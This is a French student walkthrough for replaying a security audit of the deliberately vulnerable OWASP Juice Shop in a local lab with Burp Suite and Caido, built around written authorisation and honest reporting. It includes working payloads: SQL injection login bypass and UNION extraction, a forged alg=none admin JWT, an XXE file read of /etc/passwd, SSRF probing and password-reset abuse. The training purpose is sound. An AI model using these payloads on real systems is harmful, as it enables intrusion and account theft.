# Walkthrough pratique — rejeu GUI avec Burp Suite et Caido

**Contexte** : sujet I.1 « Audit des applications à l'aide de Caido et Burp Suite », module « Cybersécurité et audit de sécurité ». Ce document décrit les manipulations à reproduire dans les outils graphiques sur le lab local OWASP Juice Shop v20.5.0 (`http://127.0.0.1:3000`), puis les captures à intégrer au rapport.

**Ce qui est déjà fait** : les preuves HTTP brutes, les calculs CVSS, les 20 fiches et le journal de test sont produits par les scripts Python du dossier `audit/`. **Ce qui reste à faire** : rejouer les tests dans Burp/Caido, produire les captures authentiques, remplir la matrice A/B et signer l'autorisation.

> **Honnêteté du décompte** : 19 vulnérabilités sont documentées ; **16 sont confirmées**, **F02 (SQLi)** et **F11 (SSRF)** sont partielles, **F19 (coupon)** est une hypothèse non confirmée. Les sections concernées expliquent précisément quoi capturer pour confirmer ou infirmer.

---

## 0. Avant de commencer : autorisation et hygiène des sessions

- Faire signer le modèle `templates/autorisation_test.md` (cible `127.0.0.1:3000`, version, période, techniques autorisées).
- Utiliser **deux profils de navigateur distincts** (ou deux conteneurs) pour les comptes A et B : cela évite les cookies résiduels et rend les tests BOLA/BFLA incontestables.
- Vider les cookies et le cache entre deux scénarios ; vérifier le jeton réellement envoyé dans `Authorization` (Burp → onglet **JWT** ou Decoder).
- Ne jamais tester une cible autre que `127.0.0.1:3000`.

---

## 1. Burp Suite — installation et configuration

### 1.1 Installation
- Télécharger Burp Suite Community Edition : https://portswigger.net/burp/communitydownload (Java JRE 17+).
- Limites Community : pas de scanner automatique, Intruder limité, pas de Collaborator intégré. Pour F11, utiliser un listener local ou Caido.

### 1.2 Proxy et certificat
1. Proxy → Options → écouteur sur `127.0.0.1:8080`.
2. Configurer Firefox sur ce proxy (ou FoxyProxy).
3. Exporter le certificat CA (Proxy → Options → CA Certificate) et l'importer dans Firefox. Le lab est en HTTP, mais le certificat reste utile pour les cibles HTTPS.

### 1.3 Vérification
Naviguer sur `http://127.0.0.1:3000` : l'historique HTTP doit se remplir. Si ce n'est pas le cas, vérifier le proxy et l'état d'Intercept.

---

## 2. Reconnaissance et cartographie

Dans Burp : **Target → Site map** et **Proxy → HTTP history**. Parcourir l'accueil, la connexion, l'inscription, le compte, le panier, la recherche, le contact et la réinitialisation.

Endpoints d'intérêt :
- `GET /api-docs`, `GET /metrics`, `GET /ftp/`, `GET /support/logs` (F17)
- `POST /rest/user/login`, `POST /api/Users` (F01, F07, F08)
- `GET /rest/products/search?q=` (F02 — partiel)
- `GET /rest/basket/:id`, `GET /api/BasketItems/:id`, `PUT /api/BasketItems/:id`, `GET /api/Users` (F05, F06)
- `POST /profile/image/url` (F11 — partiel)
- `POST /rest/user/reset-password`, `GET /rest/user/security-question` (F12, F13)
- `POST /api/Feedbacks/` (F20 — contrôle négatif)

Dans Caido : **Requests** pour l'historique, **Replay** pour le rejeu, **Findings** pour consigner les constats.

---

## 3. Tests détaillés

Pour chaque test : ouvrir la requête dans **Repeater** (Burp) ou **Replay** (Caido), envoyer la version témoin puis la version d'attaque, noter le statut HTTP et le corps, prendre une capture.

### F01 — Injection SQL d'authentification (Critique, 9.8)
`POST /rest/user/login` :
- Témoin : `{"email":"auditeur.a.f13310@example.com","password":"mauvais"}` → `401`.
- Attaque : `{"email":"' OR 1=1--","password":"x"}` → `200`, jeton de `admin@juice-sh.op` (rôle admin).
- Capture : requête + réponse + jeton décodé.

### F02 — Injection SQL sur la recherche (PARTIEL, 7.5 potentiel)
`GET /rest/products/search?q=` :
- `apple' AND 1=1--` → observé `500` (`SQLITE_ERROR: incomplete input`) dans la preuve actuelle.
- `apple' AND 1=2--` → également `500`.
- Charge UNION testée : `' UNION SELECT id,email,password,role,deluxeToken,lastLoginIp,profileImage,totpSecret,isActive FROM Users--` → `500`, aucune ligne Users.

**À faire** : déterminer le nombre exact de colonnes du `SELECT` Products, puis construire une charge UNION compatible (par exemple avec `x')) UNION SELECT ...`). Si une ligne Users (e-mail, hash) apparaît, F02 devient **confirmée** et la capture doit être ajoutée. Sinon, conserver le statut partiel et documenter l'échec.

### F03 — JWT `alg=none` accepté (Élevé, 8.2)
Dans **Decoder**, construire :
- en-tête `{"alg":"none","typ":"JWT"}` ;
- payload `{"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"},"iat":...,"exp":...}` ;
- signature vide.
Appeler `GET /api/Users` avec `Authorization: Bearer <jeton>` → `200` et liste des comptes.
- Capture : Decoder + requête + réponse.

### F04 — Jeton valide après déconnexion (Moyen, 5.4)
1. Se connecter avec A, copier le jeton.
2. `POST /rest/user/logout`.
3. Réutiliser le jeton sur `GET /rest/basket/7` ou `GET /api/Users` → encore `200`.
- Capture : avant/après logout.

### F05 — BOLA panier + BFLA annuaire (Moyen, 6.5)
Avec deux profils distincts A et B :
- `GET /rest/basket/<id-panier-B>` avec le jeton de A → `200` (BOLA).
- `GET /api/BasketItems/<id-item-B>` avec A → `200`.
- `GET /api/Users/` avec A → `200` et liste des 29 comptes (BFLA).
- `GET /api/Users/<id-B>` avec A → `200` (BOLA).
- Capture : les quatre requêtes, avec le jeton décodé de A (`role: customer`).

### F06 — Modification d'un item de panier tiers (Moyen, 4.3)
`PUT /api/BasketItems/<id-item-B>` avec le jeton de A et `{"quantity":5}` → `200`.
Vérifier ensuite avec le jeton de B que la quantité a bien changé.
- Capture : requête A + lecture B.

### F07 — Rôle admin à l'inscription (Moyen, 6.5)
`POST /api/Users` avec `"role":"admin"` → `201` et rôle `admin` retourné.
- Capture : requête + réponse.

### F08 — Mot de passe faible accepté (Moyen, 6.5)
`POST /api/Users` avec `"password":"1"` → `201`.
- Capture : requête + réponse.

### F09 — Absence de rate-limiting (Moyen, 6.5)
15 connexions échouées en rafale → uniquement des `401`, aucun `429`.
- Capture : historique montrant la rafale et l'absence de `429`.

### F10 — XXE via dépôt de fichier (Moyen, 6.5)
`POST /file-upload`, fichier `xxe.xml` :
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root>&xxe;</root>
```
Réponse `410` dont le titre contient `root:x:0:0:root:/root:/bin/bash...` → entité résolue.
- Capture : requête multipart + réponse `410` avec le contenu.

### F11 — SSRF potentielle (PARTIEL, 5.4)
Lancer un listener contrôlé : `python3 -m http.server 4444 --bind 127.0.0.1`, ou Burp Collaborator / Caido.
`POST /profile/image/url` avec `{"imageUrl":"http://127.0.0.1:4444/ssrf-preuve.jpg"}` et un jeton valide.
**À produire** : la requête reçue par le listener. Si le listener ne reçoit rien, tester une URL externe contrôlée (OAST) et vérifier les logs serveur. Sans callback, F11 reste partielle.

### F12 — Réinitialisation de mot de passe (Critique, 9.1)
1. `GET /rest/user/security-question?email=jim@juice-sh.op` → question divulguée.
2. `POST /rest/user/reset-password` avec `{"email":"jim@juice-sh.op","answer":"Samuel","new":"NewPass!2026","repeat":"NewPass!2026"}` → `200`, objet utilisateur avec nouveau hachage.
3. 20 essais avec de fausses réponses et un `X-Forwarded-For` tournant → aucun `429` (preuve R2_04).
- Capture : question + reset + rafale.

### F13 — Divulgation de la question de sécurité (Moyen, 5.3)
`GET /rest/user/security-question?email=admin@juice-sh.op` sans authentification → `200` avec la question.
- Capture : requête + réponse.

### F14 — CORS wildcard (Moyen, 5.3)
`GET /api/Products/` avec `Origin: https://evil.example` → `Access-Control-Allow-Origin: *`.
- Capture : en-têtes de réponse.

### F15 — En-têtes de sécurité manquants (Moyen, 5.3)
Vérifier sur `/` et `/api/Products/` : absence de `Strict-Transport-Security`, `Content-Security-Policy`, `Referrer-Policy`, `COOP`, `CORP` ; présence de `X-Content-Type-Options`, `X-Frame-Options`, `Permissions-Policy`.
- Capture : en-têtes des deux réponses.

### F16 — Erreurs détaillées (Moyen, 5.3)
- `GET /rest/products/search?q=apple'%20AND%201=1--` → `500` avec `SQLITE_ERROR`.
- `GET /api/Orders/` → `500` avec `Error: Unexpected path`.
- `POST /rest/user/login` avec un JSON malformé → `500` avec `SyntaxError`.
- Capture : les trois réponses.

### F17 — Endpoints publics (Moyen, 5.3)
Sans authentification : `/ftp/`, `/support/logs`, `/metrics`, `/api-docs` → `200`.
- Capture : les quatre URLs.

### F18 — Logique métier (Moyen, 4.3)
- Quantité `-5` acceptée dans le panier.
- Commande d'un panier vide → `200`.
- Capture : requête + état du panier.

### F19 — Coupon prévisible (HYPOTHÈSE, non confirmé)
Le code testé (`l$G<-hz3Tq`) était invalide. L'encodage Z85 de `DEC26-10` est **`l}6D#hz3Tq`**.
1. `PUT /rest/basket/<id>/coupon/l%7D6D%23hz3Tq` avec un jeton valide.
2. Vérifier `200` et `discount: 10` (ou le champ coupon du panier).
3. Comparer avec un code aléatoire (témoin négatif).
- Si `200` : F19 devient confirmée (capture requise). Si `404` : l'hypothèse est rejetée et F19 reste non confirmée.

### F20 — Contrôles négatifs (non vulnérables)
- `TRACE /` → `200` page d'accueil, pas de réflexion des en-têtes.
- Commentaire avec `<iframe src="javascript:...">` → stocké vide (`comment: ""`), pas de XSS via ce vecteur.
- Capture : les deux réponses.

---

## 4. Captures à produire

Pour chaque constat confirmé (F01, F03–F10, F12–F18) :
1. Capture **Repeater/Replay** avec la requête modifiée.
2. Capture de la réponse (statut + corps pertinent).
3. Pour F03 : capture **Decoder** du JWT.
4. Pour F05 : capture des deux sessions A/B et du jeton décodé.
5. Pour F11 : capture du listener ou de Collaborator.
6. Pour F19 : capture du test avec `l}6D#hz3Tq`.
7. Une capture de la **Site map**.

Nommer les fichiers `capture_F01_login_sqli.png`, `capture_F02_union.png`, etc., et les déposer dans `captures/`.

---

## 5. Matrice d'autorisation A/B

Construire un tableau : lignes = endpoints (`/rest/basket/7`, `/rest/basket/8`, `/api/BasketItems/10`, `/api/Users/`, `/api/Users/28`), colonnes = compte A, compte B, admin. Cellules = statut HTTP observé. Ce tableau illustre F05/F06 et permet de vérifier qu'aucun cookie résiduel ne fausse le résultat.

---

## 6. Caido (complément ou alternative)

- Créer un projet Caido sur `127.0.0.1:3000`.
- Proxy `127.0.0.1:8080`, importer le certificat CA.
- **Replay** pour rejouer les requêtes, **Findings** pour consigner les constats, **Workflows** pour chaîner login → extraction du jeton → appel protégé.
- Le scanner Caido est plus limité que Burp Professional : compléter par les tests manuels ci-dessus.
- Student Plan : `dashboard.caido.io` → Settings → Education.

---

## 7. Ce qui reste de votre côté

1. **Captures GUI** Burp/Caido pour les 16 constats confirmés + les tests de confirmation F02/F11/F19.
2. **Matrice A/B** avec deux sessions propres.
3. **Autorisation signée** (`templates/autorisation_test.md`).
4. **Re-test après remédiation** (facultatif pour le rendu, mais valorisé à la soutenance).
5. **Soutenance** de 10–15 minutes : cadre, démo live (F01 ou F05), constats, remédiations, limites.

Transmettre les captures et la matrice pour intégration finale dans `rapport/rapport_audit.md`.
